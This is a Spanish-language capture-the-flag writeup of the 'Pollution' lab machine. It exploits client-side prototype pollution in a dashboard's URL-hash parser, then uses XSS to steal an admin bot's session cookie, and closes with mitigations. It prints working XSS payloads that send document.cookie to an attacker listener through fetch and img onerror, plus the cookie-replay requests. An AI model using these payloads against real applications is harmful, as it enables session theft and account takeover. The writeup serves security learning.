# Writeup: Pollution (HackSmarter — Media)

Pollution es una máquina **Media** que simula una versión de staging de un panel de **Managed SOC** antes de ser desplegada en producción. El compromiso comienza con credenciales de bajo privilegio (`pentester:HackSmarter123`) que dan acceso al dashboard. La enumeración revela una funcionalidad de **mensajería interna** (`/api/mail/send`) que renderiza el cuerpo del mensaje como HTML en el navegador del administrador. Un primer intento de XSS clásico con `<img onerror>` tuvo problemas de escaping de comillas y no funcionó, pero el análisis del JavaScript del dashboard reveló una **Client-Side Prototype Pollution** en `syncState`, la función que parsea `window.location.hash` y fusiona los parámetros en el objeto `options` de la aplicación. Contaminando `Object.prototype.renderCallback` vía `#__proto__.renderCallback=<payload>`, se consigue que la rama que usa `createContextualFragment` + `appendChild` (que ejecuta HTML/JS) se active en lugar de la rama segura con `innerText`. Enviando esa URL al administrador a través de la mensajería interna, el bot headless de administración la visita, ejecuta el XSS y exfiltra su cookie de sesión (`HS_ADMIN_7721_SECURE_AUTH_TOKEN`). Con esa cookie se accede a `/incident-response` como administrador y se obtiene la flag.

---

## Objetivo / Alcance

Eres miembro del Hack Smarter Red Team y tu organización está comenzando a implementar un servicio SOC gestionado. Se te ha proporcionado acceso a una versión de staging de la aplicación web antes de que se publique en producción. > Nota de Tyler: ¿Es intencional el typo? Fingamos que sí.

Las credenciales a continuación reflejan a un cliente. ¿Puedes elevar tus privilegios y convertirte en Administrador?

```
pentester:HackSmarter123
```

---

## Fase 1: Reconocimiento

Escaneo de puertos completo:

```bash
sudo nmap -sS --min-rate 500 -p- -Pn -n -vv 10.1.211.195 -oG allPorts
```

**Resultado (extracto):**

```
PORT     STATE SERVICE REASON
22/tcp   open  ssh     syn-ack ttl 62
3000/tcp open  ppp     syn-ack ttl 62
```

Escaneo de servicios y versiones:

```bash
nmap -sCV -p 22,3000 10.1.211.195 -oN targeted
```

**Resultado:**

```
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
3000/tcp open  http    Node.js Express framework
|_http-title: Hacksmarter | Login
```

**Observaciones clave:**

- **SSH** en el puerto 22 con OpenSSH 8.9p1 sobre Ubuntu.
- **HTTP** en el puerto 3000, servido por **Node.js Express**, con un panel de login.
- El framework (`X-Powered-By: Express`) confirma el stack: aplicaciones Express suelen tener vulnerabilidades de **prototype pollution** derivadas de malas prácticas al fusionar objetos.

---

## Fase 2: Enumeración del panel

Al autenticarnos con `pentester:HackSmarter123` en `http://10.1.211.195:3000/`, el panel nos redirige al dashboard del **Managed SOC Service**.

La funcionalidad **System Search** no parece proporcionar información interesante: solo imprime el input que se le pasa. Sin embargo, el análisis del código fuente de la página revela la lógica de esa búsqueda (ver Fase 4).

Existe también un panel **Internal Messenger** que permite enviar mensajes al administrador. Al probar la funcionalidad, confirmamos que el endpoint `POST /api/mail/send` acepta un JSON con `to`, `subject` y `body`:

**Solicitud:**

```http
POST /api/mail/send HTTP/1.1
Host: 10.1.211.195:3000
Content-Type: application/json
Cookie: user=pentester

{"to":"admin@hacksmarter.local","subject":"test","body":"test"}
```

**Respuesta:**

```json
{"status":"Sent"}
```

**Hallazgo:** la aplicación permite enviar correos arbitrarios al administrador. El cuerpo del mensaje será renderizado en el navegador del admin (headless Chrome, como veremos).

En la enumeración de rutas, se identifica `/incident-response`, que responde `403 Forbidden` con nuestra cookie de `pentester`:

**Solicitud:**

```http
GET /incident-response HTTP/1.1
Host: 10.1.211.195:3000
Cookie: user=pentester
```

**Respuesta:**

```
HTTP/1.1 403 Forbidden
Content-Length: 22

<h1>403 Forbidden</h1>
```

**Hallazgo:** `/incident-response` está restringida a administradores. Es el objetivo final: si obtenemos una cookie de admin, podremos acceder.

---

## Fase 3: Primer intento de XSS en el correo

Como el cuerpo del correo se renderiza en el navegador del admin, probamos un XSS básico con una etiqueta `<img>` que apunte a nuestra máquina:

```json
{"to":"admin@hacksmarter.local","subject":"test","body":"<img src=http://10.200.127.136:4444/test></img>"}
```

**Resultado en el listener:**

```
connect to [10.200.127.136] from (UNKNOWN) [10.1.211.195] 49888
GET /test%3E%3C/img%3E HTTP/1.1
Host: 10.200.127.136:4444
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/143.0.0.0 Safari/537.36
```

**Hallazgo:** confirmamos que el cuerpo del correo **se renderiza como HTML** en un **HeadlessChrome** (el "admin bot" que revisa los correos). El XSS es viable en principio.

El siguiente intento fue robar la cookie con un `onerror`:

```json
{"to":"admin@hacksmarter.local","subject":"test","body":"<img src=x onerror=\"new Image().src='http://10.200.127.136:8000/?c='+document.cookie\">"}
```

**Resultado en el servidor HTTP:**

```
10.1.211.195 - - [29/Nov/2026 18:47:32] "GET /?c=%27+document.cookie%22%3E HTTP/1.1" 200 -
```

URL decodificada: `GET /?c='+document.cookie">`

**Análisis del fallo:** el navegador del admin recibió el cuerpo del correo, pero el `onerror` no se ejecutó como JavaScript. El texto literal `'+document.cookie">` llegó al servidor, lo que indica que el atributo `onerror` no se interpretó como código, probablemente por el manejo de comillas dentro del JSON y del atributo HTML. En lugar de depurar el escaping, decidimos analizar el JavaScript del dashboard para encontrar un vector más fiable.

---

## Fase 4: Análisis del código JavaScript — Client-Side Prototype Pollution

En el código fuente del dashboard encontramos el siguiente bloque:

```javascript
function showTab(tab) {
    document.getElementById('tab-audit').classList.add('hidden');
    document.getElementById('tab-mail').classList.add('hidden');
    document.getElementById('tab-'+tab).classList.remove('hidden');
    document.getElementById('tab-title').innerText = tab === 'audit' ? 'Audit Log Management' : 'Webmail';
}

function syncState(params, target) {
    params.split('&').forEach(pair => {
        const index = pair.indexOf('=');
        if (index === -1) return;

        const key = pair.substring(0, index);
        const value = pair.substring(index + 1);

        const path = key.split('.');
        let current = target;

        for (let i = 0; i < path.length; i++) {
            const part = decodeURIComponent(path[i]);
            if (i === path.length - 1) {
                current[part] = decodeURIComponent(value);
            } else {
                current[part] = current[part] || {};
                current = current[part];
            }
        }
    });
}

function executeSearch() {
    const results = document.getElementById('results');
    let options = { prefix: "Searching: " };
    if (window.location.hash) syncState(window.location.hash.substring(1), options);

    if (options.renderCallback) {
        const frag = document.createRange().createContextualFragment(options.renderCallback);
        results.innerHTML = "";
        results.appendChild(frag);
    } else {
        results.innerText = options.prefix + (document.getElementById('searchInput').value || "All Logs");
    }
}

window.onload = () => {
    const user = document.cookie.split('; ').find(row => row.startsWith('user='))?.split('=')[1];
    document.getElementById('current-user').innerText = user || "Guest";
    executeSearch();
};
window.onhashchange = executeSearch;
```

### 4.1 La rama segura y la rama peligrosa

`executeSearch` tiene **dos ramas**:

- **Rama segura**: si `options.renderCallback` es falsy, se usa `results.innerText = ...`. `innerText` trata la entrada como **texto plano**, saneando cualquier HTML/JS. Por eso el "System Search" no es vulnerable: cualquier payload se muestra como texto literal.

- **Rama peligrosa**: si `options.renderCallback` es truthy, se usa `document.createRange().createContextualFragment(options.renderCallback)` seguido de `results.appendChild(frag)`. `createContextualFragment` **parsea HTML** y `appendChild` lo inserta en el DOM, ejecutando cualquier `<img onerror>`, `<script>`, `<svg onload>`, etc.

Para activar la rama peligrosa, basta con que `options.renderCallback` exista. `options` se inicializa como `{ prefix: "Searching: " }`, sin `renderCallback`. Pero `syncState` fusiona el hash de la URL en `options`.

### 4.2 ¿Qué es Prototype Pollution?

JavaScript usa **herencia basada en prototipos**: cada objeto tiene un enlace interno (`[[Prototype]]`) a otro objeto del que hereda propiedades. El objeto base de todos los objetos es `Object.prototype`. Cuando accedes a una propiedad que no existe en un objeto, JavaScript la busca en su prototipo y, si no está, en el prototipo del prototipo, hasta llegar a `Object.prototype`.

```
options  ──[[Prototype]]──▶  Object.prototype
```

Si `options.renderCallback` no existe como propiedad propia, JavaScript busca en `Object.prototype.renderCallback`. Si alguien escribe en `Object.prototype.renderCallback`, **todos los objetos del programa** (incluido cualquier `options` creado después) heredarán esa propiedad.

**Prototype Pollution** es la vulnerabilidad que permite a un atacante escribir en `Object.prototype` (o en cualquier prototipo). Una vez contaminado, cualquier comprobación del tipo `if (obj.foo)` o `if (obj.foo === undefined)` se ve afectada, y cualquier objeto hereda la propiedad.

### 4.3 Cómo `syncState` permite la contaminación

`syncState` itera sobre cada par `key=value` del hash, separa `key` por `.` y navega por el objeto `target` (que es `options`) creando objetos intermedios si no existen:

```javascript
const path = key.split('.');           // "__proto__.renderCallback" → ["__proto__", "renderCallback"]
let current = target;                  // options

for (let i = 0; i < path.length; i++) {
    const part = decodeURIComponent(path[i]);
    if (i === path.length - 1) {
        current[part] = decodeURIComponent(value);   // asignación final
    } else {
        current[part] = current[part] || {};          // crear intermedio si no existe
        current = current[part];                      // descender
    }
}
```

Con `key = "__proto__.renderCallback"`:

- `path = ["__proto__", "renderCallback"]`.
- Iteración `i=0`: `part = "__proto__"`, no es la última, así que `current["__proto__"] = current["__proto__"] || {}`. `options.__proto__` **ya existe** (es `Object.prototype`), así que `current` pasa a ser `Object.prototype`.
- Iteración `i=1`: `part = "renderCallback"`, es la última, así que `Object.prototype.renderCallback = <valor>`.

**Resultado:** `Object.prototype.renderCallback` queda contaminado globalmente. Cualquier objeto nuevo (incluido el `options` de la siguiente llamada a `executeSearch`) heredará `renderCallback`.

### 4.4 Por qué el hash controla la ejecución

El hash de la URL (`window.location.hash`) es **controlable por el atacante** y **no se envía al servidor**. Basta con que la víctima navegue a:

```
http://10.1.211.195:3000/dashboard#__proto__.renderCallback=<payload>
```

Al cargar la página:

1. `window.onload` dispara `executeSearch()`.
2. `executeSearch` crea `options = { prefix: "Searching: " }` y llama a `syncState(hash, options)`.
3. `syncState` parsea `__proto__.renderCallback=<payload>` y escribe en `Object.prototype.renderCallback`.
4. `if (options.renderCallback)` es **truthy** (heredado del prototipo).
5. Se ejecuta la rama peligrosa: `createContextualFragment(<payload>)` + `appendChild` → **XSS**.

Además, `window.onhashchange = executeSearch` significa que cualquier cambio de hash (incluso sin recargar la página) vuelve a ejecutar `executeSearch`, por lo que el XSS se dispara también si el hash se modifica dinámicamente.

### 4.5 Verificación del XSS con la víctima controlada

Antes de atacar al admin, verificamos el XSS contra nuestra propia sesión (`pentester`). Levantamos un servidor HTTP en el puerto 8001:

```bash
python3 -m http.server 8001
```

Navegamos a:

```
http://10.1.211.195:3000/dashboard#__proto__.renderCallback=<img src=x onerror="fetch('http://10.200.127.136:8001?c='+document.cookie)">
```

**Resultado en el servidor:**

```
10.200.127.136 - - [29/Nov/2026 19:12:44] "GET /?c=user=pentester HTTP/1.1" 200 -
```

**Hallazgo:** la cookie de `pentester` (`user=pentester`) se ha exfiltrado. El XSS basado en DOM vía Prototype Pollution **funciona**.

---

## Fase 5: Ataque al admin vía mensajería interna

Con el XSS verificado, enviamos al administrador un correo que contenga la URL maliciosa. El cuerpo del mensaje se renderiza como HTML en el HeadlessChrome del admin, y este (o un bot) navega a la URL. Para evitar problemas de comillas, usamos **comillas simples en el atributo** `onerror` y **backticks** en el template literal de `fetch`:

**Solicitud:**

```http
POST /api/mail/send HTTP/1.1
Host: 10.1.211.195:3000
Content-Type: application/json
Cookie: user=pentester

{"to":"admin@hacksmarter.local","subject":"t3","body":"http://10.1.211.195:3000/dashboard#__proto__.renderCallback=<img src=x onerror='fetch(`http://10.200.127.136:8001?c=`+document.cookie)'>"}
```

**Resultado en el servidor HTTP:**

```
10.1.211.195 - - [29/Nov/2026 19:49:22] "GET /?c=session=HS_ADMIN_7721_SECURE_AUTH_TOKEN;%20user=admin HTTP/1.1" 200 -
```

URL decodificada:

```
GET /?c=session=HS_ADMIN_7721_SECURE_AUTH_TOKEN; user=admin
```

**Hallazgo:** el HeadlessChrome del administrador ha visitado la URL, el XSS se ha disparado y ha exfiltrado su cookie:

```
session=HS_ADMIN_7721_SECURE_AUTH_TOKEN; user=admin
```

---

## Fase 6: Acceso como administrador

Introducimos las cookies exfiltradas en el navegador (o vía `curl` / Burp):

- `session=HS_ADMIN_7721_SECURE_AUTH_TOKEN`
- `user=admin`

Navegamos a `/incident-response` con estas cookies y obtenemos la flag.

**Solicitud:**

```http
GET /incident-response HTTP/1.1
Host: 10.1.211.195:3000
Cookie: session=HS_ADMIN_7721_SECURE_AUTH_TOKEN; user=admin
```

**Resultado:** la página `/incident-response` se carga como administrador y contiene la flag.

---

## 📌 Conclusión

1. **Reconocimiento** → panel Express en el puerto 3000, SSH en 22.
2. **Enumeración** → `/api/mail/send` permite enviar correos al admin; `/incident-response` está restringido.
3. **Primer intento de XSS** → `<img onerror>` con comillas dobles falla por escaping del JSON y del atributo HTML.
4. **Análisis del JavaScript** → `syncState` fusiona el hash de la URL en `options` sin validar claves, permitiendo Prototype Pollution.
5. **Contaminación de `Object.prototype.renderCallback`** → activa la rama de `createContextualFragment` + `appendChild` en lugar de `innerText`.
6. **Verificación del XSS** → exfiltración de la cookie propia de `pentester`.
7. **Ataque al admin** → envío de la URL maliciosa por mensajería interna, el bot headless navega, XSS ejecuta y exfiltra `session=HS_ADMIN_7721_SECURE_AUTH_TOKEN; user=admin`.
8. **Acceso como admin** → `/incident-response` con las cookies exfiltradas → flag.

---

## 📚 Lecciones aprendidas

1. **La Prototype Pollution del lado del cliente es una vulnerabilidad de XSS encubierta**  
   Cuando el código fusiona input del usuario en un objeto sin validar claves, `__proto__`, `constructor` y `prototype` permiten escribir en `Object.prototype`. Cualquier comprobación de propiedad (`if (obj.foo)`) pasa a ser controlable por el atacante.

2. **`innerText` no salva la aplicación si hay una rama alternativa con `innerHTML`**  
   La rama segura usa `innerText` (texto plano), pero la rama peligrosa usa `createContextualFragment` + `appendChild`, que sí ejecuta HTML. Basta con activar la rama peligrosa contaminando la condición que la selecciona.

3. **El hash de la URL es input del atacante**  
   `window.location.hash` no se envía al servidor, pero el JavaScript del cliente lo procesa. Cualquier app que parsee el hash y lo use para construir objetos o DOM debe validar las claves y congelar prototipos.

4. **El HeadlessChrome de administración es un vector de XSS**  
   En entornos con "admin bots" que revisan correos, formularios o reportes, cualquier HTML renderizado por el bot es una oportunidad de XSS. El atacante solo necesita que el bot visite una URL o renderice un cuerpo HTML.

5. **La exfiltración vía `fetch` con template literals evita problemas de comillas**  
   Usar backticks en `fetch(`http://...?c=`+document.cookie)` y comillas simples en el atributo `onerror` evita el doble escaping que rompió el primer intento. Los backticks permiten interpolar sin comillas dobles.

6. **Mitigaciones para Prototype Pollution**  
   - `Object.freeze(Object.prototype)` al inicio de la app.
   - Usar `Map` en lugar de objetos para fusiones dinámicas.
   - Validar que las claves no sean `__proto__`, `constructor` ni `prototype` antes de asignar.
   - Usar `Object.create(null)` para objetos que no necesitan herencia.
   - Librerías modernas (`lodash` ≥ 4.17.21) ya mitigan este vector en sus funciones de merge.
